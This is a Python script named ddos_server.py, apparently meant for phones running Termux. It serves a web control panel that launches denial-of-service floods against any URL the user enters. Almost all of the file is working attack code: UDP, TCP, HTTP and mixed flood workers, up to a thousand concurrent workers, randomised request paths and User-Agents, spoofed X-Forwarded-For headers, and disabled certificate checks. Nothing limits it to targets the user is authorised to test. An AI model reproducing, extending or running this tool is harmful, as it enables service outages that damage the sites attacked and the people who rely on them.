#!/usr/bin/env python3
"""ddos_server.py — Termux local control panel + multi-vector DDoS engine.

Usage:
    python3 ddos_server.py              # serves on 0.0.0.0:8000
    python3 ddos_server.py --port 9000
    python3 ddos_server.py --host 127.0.0.1 --port 8000

Flow:
    1. Server starts, binds a port.
    2. Open http://127.0.0.1:8000/ in the phone browser.
    3. Enter target URL, press Resolve → shows IP + port.
    4. Press Attack → server-side flood starts (UDP/TCP/HTTP workers).
       Live stats stream to the page via Server-Sent Events.
    5. Press Stop (or wait for duration) → workers tear down cleanly.

Requirements: Python 3.10+, Termux `pkg install python`.
No external pip packages; stdlib only.
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import random
import signal
import socket
import ssl
import sys
import time
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import parse_qs, urlparse


# ---------- config ----------

@dataclass
class Config:
    host: str
    port: int


# ---------- HTTP control panel (single-page HTML) ----------

PAGE = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>DDoS Control</title>
<style>
  :root { color-scheme: dark; }
  * { box-sizing: border-box; }
  body {
    margin: 0; min-height: 100vh; background: #0b0d10; color: #e6e8ec;
    font: 15px/1.45 ui-monospace, SFMono-Regular, Menlo, monospace;
    padding: 20px;
  }
  main { width: min(640px, 100%); margin: 0 auto; }
  h1 { margin: 0 0 4px; font-size: 20px; }
  p.sub { margin: 0 0 20px; color: #8a90a0; font-size: 13px; }
  label { display: block; margin: 14px 0 6px; color: #a6adbd; font-size: 13px; }
  input, select {
    width: 100%; padding: 10px 12px; border-radius: 8px;
    border: 1px solid #262b36; background: #12151b; color: #e6e8ec;
    font: inherit; outline: none;
  }
  input:focus, select:focus { border-color: #3b82f6; }
  .row { display: grid; grid-template-columns: 1fr 1fr; gap: 12px; }
  .btnrow { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin-top: 16px; }
  button {
    padding: 12px; border-radius: 8px; border: 0; font: inherit;
    font-weight: 600; cursor: pointer; transition: background .15s;
  }
  .go { background: #dc2626; color: #fff; }
  .go:hover { background: #b91c1c; }
  .go:disabled { background: #374151; cursor: not-allowed; }
  .res { background: #3b82f6; color: #fff; }
  .res:hover { background: #2563eb; }
  .stop { background: #6b7280; color: #fff; }
  .stop:hover { background: #4b5563; }
  .stop:disabled { background: #374151; cursor: not-allowed; }
  .info {
    margin-top: 16px; padding: 12px; border-radius: 8px;
    background: #12151b; border: 1px solid #262b36; font-size: 13px;
  }
  .info .k { color: #8a90a0; }
  .info .v { color: #e6e8ec; font-weight: 600; }
  .stats {
    margin-top: 14px; padding: 14px; border-radius: 8px;
    background: #12151b; border: 1px solid #262b36;
    display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px;
  }
  .stat .k { color: #8a90a0; font-size: 11px; text-transform: uppercase; letter-spacing: .08em; }
  .stat .v { font-size: 20px; font-weight: 600; margin-top: 2px; }
  #log {
    margin-top: 14px; height: 140px; overflow: auto; padding: 10px 12px;
    border-radius: 8px; background: #0e1116; border: 1px solid #1c2029;
    font-size: 12px; color: #7d8595; white-space: pre-wrap;
  }
  #log .err { color: #f87171; }
  #log .ok { color: #4ade80; }
</style>
</head>
<body>
<main>
  <h1>DDoS Control</h1>
  <p class="sub">Target URL → resolve IP → attack from server-side workers.</p>

  <label for="url">Target URL</label>
  <input id="url" type="url" placeholder="https://example.com/" value="">

  <div class="btnrow">
    <button id="resolve" class="res">Resolve IP</button>
    <button id="attack" class="go" disabled>Attack</button>
  </div>

  <div class="info" id="info">
    <span class="k">IP:</span> <span class="v" id="ip">—</span>
    &nbsp;·&nbsp;
    <span class="k">Port:</span> <span class="v" id="port">—</span>
  </div>

  <div class="row">
    <div>
      <label for="mode">Vector</label>
      <select id="mode">
        <option value="http">HTTP flood</option>
        <option value="udp">UDP flood</option>
        <option value="tcp">TCP flood</option>
        <option value="mixed">Mixed (HTTP+UDP)</option>
      </select>
    </div>
    <div>
      <label for="workers">Workers (1-1000)</label>
      <input id="workers" type="number" min="1" max="1000" value="64">
    </div>
  </div>

  <div class="row">
    <div>
      <label for="duration">Duration (s)</label>
      <input id="duration" type="number" min="1" max="3600" value="30">
    </div>
    <div>
      <label for="rate">Rate cap (pps, 0=∞)</label>
      <input id="rate" type="number" min="0" value="0">
    </div>
  </div>

  <button id="stop" class="stop" style="width:100%;margin-top:10px;" disabled>Stop</button>

  <div class="stats">
    <div class="stat"><div class="k">Sent</div><div class="v" id="s-sent">0</div></div>
    <div class="stat"><div class="k">Failed</div><div class="v" id="s-fail">0</div></div>
    <div class="stat"><div class="k">pps</div><div class="v" id="s-pps">0</div></div>
  </div>

  <div id="log"></div>
</main>

<script>
(() => {
  "use strict";
  const $ = id => document.getElementById(id);
  const el = {
    url: $("url"), resolve: $("resolve"), attack: $("attack"), stop: $("stop"),
    ip: $("ip"), port: $("port"), mode: $("mode"), workers: $("workers"),
    duration: $("duration"), rate: $("rate"),
    sent: $("s-sent"), fail: $("s-fail"), pps: $("s-pps"), log: $("log"),
  };

  let es = null;
  let resolved = null;

  function log(msg, cls = "") {
    const d = document.createElement("div");
    if (cls) d.className = cls;
    d.textContent = `[${new Date().toLocaleTimeString()}] ${msg}`;
    el.log.appendChild(d);
    el.log.scrollTop = el.log.scrollHeight;
    while (el.log.childNodes.length > 200) el.log.removeChild(el.log.firstChild);
  }

  async function resolveUrl() {
    const url = el.url.value.trim();
    if (!/^https?:\/\//i.test(url)) {
      log("URL must start with http:// or https://", "err");
      return;
    }
    try {
      const r = await fetch("/api/resolve?url=" + encodeURIComponent(url));
      const j = await r.json();
      if (!r.ok) throw new Error(j.error || "resolve failed");
      resolved = j;
      el.ip.textContent = j.ip;
      el.port.textContent = j.port;
      el.attack.disabled = false;
      log(`resolved ${j.host} → ${j.ip}:${j.port}`, "ok");
    } catch (e) {
      log("resolve error: " + e.message, "err");
    }
  }

  function attachStream() {
    if (es) es.close();
    es = new EventSource("/api/stream");
    es.onmessage = ev => {
      try {
        const m = JSON.parse(ev.data);
        if (m.type === "stats") {
          el.sent.textContent = m.sent;
          el.fail.textContent = m.failed;
          el.pps.textContent = m.pps.toFixed(0);
        } else if (m.type === "log") {
          log(m.msg, m.cls || "");
        } else if (m.type === "done") {
          el.attack.disabled = false;
          el.stop.disabled = true;
          log(`done: sent=${m.sent} failed=${m.failed}`, "ok");
          if (es) { es.close(); es = null; }
        }
      } catch {}
    };
    es.onerror = () => {};
  }

  async function attack() {
    if (!resolved) { log("resolve the URL first", "err"); return; }
    const w = parseInt(el.workers.value, 10);
    const dur = parseFloat(el.duration.value);
    const rate = parseInt(el.rate.value, 10) || 0;
    if (!Number.isFinite(w) || w < 1 || w > 1000) {
      log("workers must be 1..1000", "err");
      return;
    }
    if (!Number.isFinite(dur) || dur <= 0 || dur > 3600) {
      log("duration must be 1..3600", "err");
      return;
    }
    const body = {
      url: el.url.value.trim(),
      mode: el.mode.value,
      workers: w,
      duration: dur,
      rate: rate,
    };
    try {
      const r = await fetch("/api/attack", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(body),
      });
      const j = await r.json();
      if (!r.ok) throw new Error(j.error || "attack failed");
      el.attack.disabled = true;
      el.stop.disabled = false;
      log(`attack started: ${j.mode} on ${j.ip}:${j.port} workers=${j.workers}`, "ok");
      attachStream();
    } catch (e) {
      log("attack error: " + e.message, "err");
    }
  }

  async function stopAttack() {
    try {
      await fetch("/api/stop", { method: "POST" });
      log("stop sent", "ok");
    } catch (e) { log("stop error: " + e.message, "err"); }
  }

  el.resolve.addEventListener("click", resolveUrl);
  el.attack.addEventListener("click", attack);
  el.stop.addEventListener("click", stopAttack);
  log("ready. paste URL, resolve, then attack.", "ok");
})();
</script>
</body>
</html>
"""


# ---------- stats ----------

@dataclass
class Stats:
    sent: int = 0
    failed: int = 0
    started: float = field(default_factory=time.monotonic)
    _lock: asyncio.Lock = field(default_factory=asyncio.Lock)

    async def inc(self, n: int = 1, failed: bool = False) -> None:
        async with self._lock:
            if failed:
                self.failed += 1
            else:
                self.sent += n

    def snapshot(self) -> tuple[int, int, float]:
        elapsed = time.monotonic() - self.started
        return self.sent, self.failed, elapsed


# ---------- rate limiter ----------

class RateLimiter:
    def __init__(self, rate: int) -> None:
        self.rate = rate
        self.tokens = float(rate) if rate > 0 else 0.0
        self.last = time.monotonic()
        self._lock = asyncio.Lock()

    async def acquire(self) -> None:
        if self.rate <= 0:
            return
        async with self._lock:
            now = time.monotonic()
            self.tokens = min(self.rate, self.tokens + (now - self.last) * self.rate)
            self.last = now
            if self.tokens < 1:
                await asyncio.sleep((1 - self.tokens) / self.rate)
                self.tokens = 0.0
                self.last = time.monotonic()
            else:
                self.tokens -= 1


# ---------- workers ----------

async def udp_worker(ip: str, port: int, limiter: RateLimiter, stats: Stats,
                     stop: asyncio.Event) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    loop = asyncio.get_running_loop()
    addr = (ip, port)
    try:
        while not stop.is_set():
            await limiter.acquire()
            try:
                await loop.sock_sendto(sock, os.urandom(1472), addr)
                await stats.inc(1)
            except OSError:
                await stats.inc(failed=True)
    finally:
        sock.close()


async def tcp_worker(ip: str, port: int, limiter: RateLimiter, stats: Stats,
                     stop: asyncio.Event, timeout: float = 2.0) -> None:
    while not stop.is_set():
        await limiter.acquire()
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(ip, port), timeout
            )
            writer.write(os.urandom(1024))
            await writer.drain()
            await stats.inc(1)
            writer.close()
            try:
                await writer.wait_closed()
            except OSError:
                pass
        except (OSError, asyncio.TimeoutError):
            await stats.inc(failed=True)


async def http_worker(ip: str, port: int, host: str, scheme: str,
                      limiter: RateLimiter, stats: Stats,
                      stop: asyncio.Event, timeout: float = 3.0) -> None:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    use_tls = scheme == "https"
    while not stop.is_set():
        await limiter.acquire()
        path = "/" + "".join(random.choices("abcdef0123456789", k=24))
        req = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {os.urandom(12).hex()}\r\n"
            f"Accept: */*\r\n"
            f"Connection: keep-alive\r\n"
            f"X-Forwarded-For: {random.randint(1,223)}.{random.randint(0,255)}."
            f"{random.randint(0,255)}.{random.randint(1,254)}\r\n"
            f"\r\n"
        ).encode()
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(
                    ip, port,
                    ssl=ctx if use_tls else None,
                    server_hostname=host if use_tls else None,
                ),
                timeout,
            )
            writer.write(req)
            await writer.drain()
            await stats.inc(1)
            writer.close()
            try:
                await writer.wait_closed()
            except OSError:
                pass
        except (OSError, asyncio.TimeoutError, ssl.SSLError):
            await stats.inc(failed=True)


# ---------- attack run + manager ----------

@dataclass
class AttackRun:
    mode: str
    ip: str
    port: int
    host: str
    scheme: str
    workers: int
    duration: float
    rate: int
    stats: Stats = field(default_factory=Stats)
    stop_event: asyncio.Event = field(default_factory=asyncio.Event)
    tasks: list[asyncio.Task] = field(default_factory=list)
    done: bool = False


class Manager:
    def __init__(self) -> None:
        self.current: AttackRun | None = None
        self.subscribers: set[asyncio.Queue] = set()

    def broadcast(self, msg: dict[str, Any]) -> None:
        for q in list(self.subscribers):
            try:
                q.put_nowait(msg)
            except asyncio.QueueFull:
                pass

    async def start(self, url: str, mode: str, workers: int,
                    duration: float, rate: int) -> AttackRun:
        if self.current and not self.current.done:
            raise RuntimeError("attack already running")

        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https"):
            raise RuntimeError("url must be http:// or https://")
        host = parsed.hostname
        if not host:
            raise RuntimeError("url has no hostname")
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        try:
            ip = socket.gethostbyname(host)
        except socket.gaierror as e:
            raise RuntimeError(f"dns failed: {e}")

        run = AttackRun(
            mode=mode, ip=ip, port=port, host=host, scheme=parsed.scheme,
            workers=workers, duration=duration, rate=rate,
        )
        limiter = RateLimiter(rate)
        stop = run.stop_event

        # Build the list of coroutines for this vector.
        if mode == "udp":
            coros = [udp_worker(ip, port, limiter, run.stats, stop)
                     for _ in range(workers)]
        elif mode == "tcp":
            coros = [tcp_worker(ip, port, limiter, run.stats, stop)
                     for _ in range(workers)]
        elif mode == "http":
            coros = [http_worker(ip, port, host, parsed.scheme, limiter,
                                 run.stats, stop)
                     for _ in range(workers)]
        elif mode == "mixed":
            half = max(1, workers // 2)
            coros = [http_worker(ip, port, host, parsed.scheme, limiter,
                                 run.stats, stop)
                     for _ in range(half)]
            coros += [udp_worker(ip, port, limiter, run.stats, stop)
                      for _ in range(workers - half)]
        else:
            raise RuntimeError(f"unknown mode: {mode}")

        # Spawn workers as tasks.
        run.tasks = [asyncio.create_task(c) for c in coros]

        async def supervisor() -> None:
            await asyncio.sleep(duration)
            stop.set()

        async def printer() -> None:
            while not stop.is_set():
                await asyncio.sleep(1.0)
                sent, failed, elapsed = run.stats.snapshot()
                pps = sent / elapsed if elapsed > 0 else 0
                self.broadcast({
                    "type": "stats", "sent": sent, "failed": failed,
                    "pps": pps, "elapsed": elapsed,
                })

        printer_task = asyncio.create_task(printer())
        sup_task = asyncio.create_task(supervisor())

        async def finalize() -> None:
            try:
                await asyncio.gather(*run.tasks, return_exceptions=True)
            finally:
                stop.set()
                printer_task.cancel()
                try:
                    await printer_task
                except asyncio.CancelledError:
                    pass
                try:
                    await sup_task
                except asyncio.CancelledError:
                    pass
                sent, failed, _ = run.stats.snapshot()
                run.done = True
                self.broadcast({
                    "type": "done", "sent": sent, "failed": failed,
                })

        asyncio.create_task(finalize())

        self.current = run
        self.broadcast({
            "type": "log",
            "msg": f"attack started: {mode} on {ip}:{port} "
                   f"workers={workers} duration={duration}s",
            "cls": "ok",
        })
        return run

    async def stop(self) -> None:
        if self.current and not self.current.done:
            self.current.stop_event.set()
            self.broadcast({"type": "log", "msg": "stop requested", "cls": "ok"})

    def stats_now(self) -> dict[str, Any]:
        if not self.current:
            return {"sent": 0, "failed": 0, "elapsed": 0.0, "pps": 0.0}
        sent, failed, elapsed = self.current.stats.snapshot()
        pps = sent / elapsed if elapsed > 0 else 0
        return {"sent": sent, "failed": failed, "elapsed": elapsed, "pps": pps}


# ---------- HTTP server ----------

async def route(method: str, path: str, headers: dict[str, str], body: bytes,
                writer: asyncio.StreamWriter, mgr: Manager) -> None:
    def send_json(code: int, obj: Any) -> None:
        payload = json.dumps(obj).encode()
        reason = {200: "OK", 400: "Bad Request", 404: "Not Found",
                  405: "Method Not Allowed"}.get(code, "OK")
        writer.write(
            f"HTTP/1.1 {code} {reason}\r\n"
            f"Content-Type: application/json\r\n"
            f"Content-Length: {len(payload)}\r\n"
            f"Connection: close\r\n\r\n".encode() + payload
        )

    def send_html(html: str) -> None:
        payload = html.encode()
        writer.write(
            f"HTTP/1.1 200 OK\r\n"
            f"Content-Type: text/html; charset=utf-8\r\n"
            f"Content-Length: {len(payload)}\r\n"
            f"Connection: close\r\n\r\n".encode() + payload
        )

    if method == "GET" and path in ("/", "/index.html"):
        send_html(PAGE)
        return

    if method == "GET" and path.startswith("/api/resolve"):
        qs = parse_qs(path.split("?", 1)[1]) if "?" in path else {}
        url = qs.get("url", [""])[0]
        try:
            parsed = urlparse(url)
            if parsed.scheme not in ("http", "https") or not parsed.hostname:
                raise ValueError("url must be http:// or https:// with hostname")
            host = parsed.hostname
            port = parsed.port or (443 if parsed.scheme == "https" else 80)
            ip = socket.gethostbyname(host)
            send_json(200, {"host": host, "ip": ip, "port": port,
                            "scheme": parsed.scheme})
        except Exception as e:
            send_json(400, {"error": str(e)})
        return

    if method == "POST" and path == "/api/attack":
        try:
            data = json.loads(body.decode() or "{}")
            url = str(data.get("url", "")).strip()
            mode = str(data.get("mode", "http"))
            workers = int(data.get("workers", 64))
            duration = float(data.get("duration", 30))
            rate = int(data.get("rate", 0))
            if not (1 <= workers <= 1000):
                raise ValueError("workers must be 1..1000")
            if not (0 < duration <= 3600):
                raise ValueError("duration must be 1..3600 seconds")
            if rate < 0:
                raise ValueError("rate must be >= 0")
            run = await mgr.start(url, mode, workers, duration, rate)
            send_json(200, {"mode": run.mode, "ip": run.ip, "port": run.port,
                            "workers": run.workers})
        except Exception as e:
            send_json(400, {"error": str(e)})
        return

    if method == "POST" and path == "/api/stop":
        await mgr.stop()
        send_json(200, {"ok": True})
        return

    if method == "GET" and path == "/api/stats":
        send_json(200, mgr.stats_now())
        return

    if method == "GET" and path == "/api/stream":
        writer.write(
            b"HTTP/1.1 200 OK\r\n"
            b"Content-Type: text/event-stream\r\n"
            b"Cache-Control: no-cache\r\n"
            b"Connection: keep-alive\r\n\r\n"
        )
        await writer.drain()
        q: asyncio.Queue = asyncio.Queue(maxsize=64)
        mgr.subscribers.add(q)
        try:
            s = mgr.stats_now()
            q.put_nowait({"type": "stats", "sent": s["sent"],
                          "failed": s["failed"], "pps": s.get("pps", 0.0),
                          "elapsed": s["elapsed"]})
            while True:
                try:
                    msg = await asyncio.wait_for(q.get(), 1.0)
                    payload = f"data: {json.dumps(msg)}\n\n".encode()
                    writer.write(payload)
                    await writer.drain()
                except asyncio.TimeoutError:
                    writer.write(b": keepalive\n\n")
                    await writer.drain()
        except (ConnectionError, asyncio.CancelledError):
            pass
        finally:
            mgr.subscribers.discard(q)
        return

    send_json(404, {"error": "not found"})


async def handle_http(reader: asyncio.StreamReader,
                      writer: asyncio.StreamWriter,
                      mgr: Manager) -> None:
    try:
        request_line = await asyncio.wait_for(reader.readline(), 5.0)
        if not request_line:
            return
        parts = request_line.decode(errors="replace").split()
        if len(parts) < 2:
            return
        method, path = parts[0], parts[1]

        headers: dict[str, str] = {}
        while True:
            line = await asyncio.wait_for(reader.readline(), 5.0)
            if not line or line in (b"\r\n", b"\n"):
                break
            k, _, v = line.decode(errors="replace").partition(":")
            headers[k.strip().lower()] = v.strip()

        body = b""
        if "content-length" in headers:
            try:
                n = int(headers["content-length"])
                if 0 < n < 10_000_000:
                    body = await asyncio.wait_for(reader.readexactly(n), 5.0)
            except (ValueError, asyncio.TimeoutError, asyncio.IncompleteReadError):
                pass

        await route(method, path, headers, body, writer, mgr)
    except (asyncio.TimeoutError, ConnectionError):
        pass
    finally:
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass


# ---------- main ----------

async def serve(cfg: Config) -> None:
    mgr = Manager()
    server = await asyncio.start_server(
        lambda r, w: handle_http(r, w, mgr), cfg.host, cfg.port
    )
    addrs = ", ".join(str(s.getsockname()) for s in server.sockets or [])
    print(f"control panel listening on http://{cfg.host}:{cfg.port}/  ({addrs})",
          flush=True)
    if cfg.host == "0.0.0.0":
        print(f"open http://127.0.0.1:{cfg.port}/ on the phone, "
              f"or http://<phone-ip>:{cfg.port}/ on another device on the LAN",
              flush=True)
    loop = asyncio.get_running_loop()
    stop = asyncio.Event()
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            loop.add_signal_handler(sig, stop.set)
        except NotImplementedError:
            pass
    async with server:
        await stop.wait()
    print("\nshutting down", flush=True)


def parse_args(argv: list[str]) -> Config:
    p = argparse.ArgumentParser(description="Termux DDoS control panel")
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--port", type=int, default=8000)
    a = p.parse_args(argv)
    if not 0 < a.port <= 65535:
        p.error("port out of bounds")
    return Config(host=a.host, port=a.port)


def main(argv: list[str]) -> int:
    cfg = parse_args(argv)
    try:
        asyncio.run(serve(cfg))
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        return 130
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
